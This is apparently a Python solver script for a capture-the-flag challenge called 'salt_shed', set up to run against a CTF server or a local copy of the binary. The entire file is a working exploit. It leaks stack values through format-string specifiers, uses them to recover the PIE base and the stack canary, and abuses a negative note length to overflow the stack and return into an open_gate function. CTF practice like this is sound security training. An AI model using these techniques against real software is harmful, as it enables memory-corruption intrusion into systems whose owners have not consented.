import os
import re
import select
import shutil
import socket
import struct
import subprocess
import sys
import tempfile

DEFAULT_HOST = "chal.tuctf.com"
DEFAULT_PORT = 30008
PIE_RET_OFF = 0x17EB
OPEN_GATE_OFF = 0x11C9
RET_GADGET_OFF = 0x1016
FLAG_RE = re.compile(rb"TUCTF\{[^}]+\}")


class SockTube:
    def __init__(self, host, port):
        self.s = socket.create_connection((host, port), timeout=6)
        self.s.settimeout(6)
        self.buf = b""

    def recvuntil(self, tok):
        while tok not in self.buf:
            d = self.s.recv(4096)
            if not d:
                raise EOFError(self.buf)
            self.buf += d
        i = self.buf.index(tok) + len(tok)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def send(self, data):
        self.s.sendall(data)

    def sendline(self, data):
        self.send(data + b"\n")

    def recvall(self):
        out = self.buf
        self.buf = b""
        try:
            while True:
                d = self.s.recv(4096)
                if not d:
                    break
                out += d
        except (socket.timeout, OSError):
            pass
        return out

    def close(self):
        try:
            self.s.close()
        except OSError:
            pass


class ProcTube:
    def __init__(self, path):
        self.p = subprocess.Popen([path], stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL)
        self.fd = self.p.stdout.fileno()
        self.buf = b""

    def recvuntil(self, tok):
        while tok not in self.buf:
            r, _, _ = select.select([self.fd], [], [], 6)
            if not r:
                raise EOFError(self.buf)
            d = os.read(self.fd, 4096)
            if not d:
                raise EOFError(self.buf)
            self.buf += d
        i = self.buf.index(tok) + len(tok)
        out, self.buf = self.buf[:i], self.buf[i:]
        return out

    def send(self, data):
        self.p.stdin.write(data)
        self.p.stdin.flush()

    def sendline(self, data):
        self.send(data + b"\n")

    def recvall(self):
        out = self.buf
        self.buf = b""
        while True:
            r, _, _ = select.select([self.fd], [], [], 2)
            if not r:
                break
            d = os.read(self.fd, 4096)
            if not d:
                break
            out += d
        return out

    def close(self):
        try:
            self.p.kill()
        except OSError:
            pass


def menu(t, choice):
    t.recvuntil(b"> ")
    t.sendline(str(choice).encode())


def exploit(t):
    names = ["%7$p.%9$p"]
    idxs = list(range(26, 41))
    for i in range(0, len(idxs), 5):
        names.append(".".join("%%%d$p" % j for j in idxs[i:i + 5]))
    for n in names:
        menu(t, 1)
        t.recvuntil(b"Truck name: ")
        t.sendline(n.encode())
        t.recvuntil(b"is on the board.")
    menu(t, 2)
    t.recvuntil(b"---- salt orders ----")
    t.recvuntil(b"  0. ")
    tail = b"  (no note)"
    line = t.recvuntil(tail)[:-len(tail)]
    parts = line.split(b".")
    low32 = int(parts[0], 16) & 0xFFFFFFFF
    pie = int(parts[1], 16) - PIE_RET_OFF
    leaks = []
    for e in range(1, len(names)):
        t.recvuntil(b"  %d. " % e)
        line = t.recvuntil(tail)[:-len(tail)]
        for v in line.split(b"."):
            if v != b"(nil)":
                leaks.append(int(v, 16))
    cand = [v for v in leaks if (v & 0xFFFFFFFF) == low32 and v != low32 and (v & 0xFF) == 0]
    if not cand:
        raise ValueError("no canary candidate")
    canary = cand[0]
    payload = b"A" * 72
    payload += struct.pack("<Q", canary) + b"B" * 8 + b"C" * 8 + b"D" * 8
    payload += struct.pack("<Q", pie + RET_GADGET_OFF) + struct.pack("<Q", pie + OPEN_GATE_OFF)
    if b"\n" in payload:
        raise ValueError("newline in payload")
    menu(t, 3)
    t.recvuntil(b"Order number: ")
    t.sendline(b"0")
    t.recvuntil(b"Note length: ")
    t.sendline(b"-1")
    t.recvuntil(b"Note: ")
    t.send(payload + b"\n")
    return pie


def run_remote(host, port):
    first = True
    for _ in range(10):
        try:
            t = SockTube(host, port)
        except OSError:
            if first:
                raise
            return None
        first = False
        try:
            exploit(t)
            out = t.recvall()
        except (EOFError, ValueError, OSError):
            t.close()
            continue
        t.close()
        m = FLAG_RE.search(out)
        if m:
            return m.group(0).decode()
    return None


def find_binary(root):
    candidates = ["challenge/salt_shed", "salt_shed", "bin/salt_shed", "artifacts/salt_shed"]
    for c in candidates:
        p = os.path.join(root, c)
        if os.path.isfile(p):
            return p
    if not os.path.isdir(root):
        return None
    for dirpath, _, filenames in os.walk(root):
        if "salt_shed" in filenames:
            return os.path.join(dirpath, "salt_shed")
    return None


def run_local(root):
    src = find_binary(root)
    if not src:
        return False
    tmp = tempfile.mkdtemp(prefix="shed_")
    dst = os.path.join(tmp, "salt_shed")
    shutil.copyfile(src, dst)
    os.chmod(dst, 0o755)
    for _ in range(10):
        t = ProcTube(dst)
        try:
            exploit(t)
            out = t.recvall()
        except (EOFError, ValueError, OSError):
            t.close()
            continue
        t.close()
        if b"The gate rolls open" in out:
            return True
    return False


def main():
    root = os.environ.get("CTF_CHALLENGE_DIR", "")
    host = os.environ.get("CTF_HOST") or DEFAULT_HOST
    port = int(os.environ.get("CTF_PORT") or DEFAULT_PORT)
    try:
        flag = run_remote(host, port)
    except OSError:
        flag = None
    if flag:
        print(flag)
        return 0
    if root and run_local(root):
        print("local exploit verified: open_gate reached")
        return 0
    return 1


if __name__ == "__main__":
    sys.exit(main())
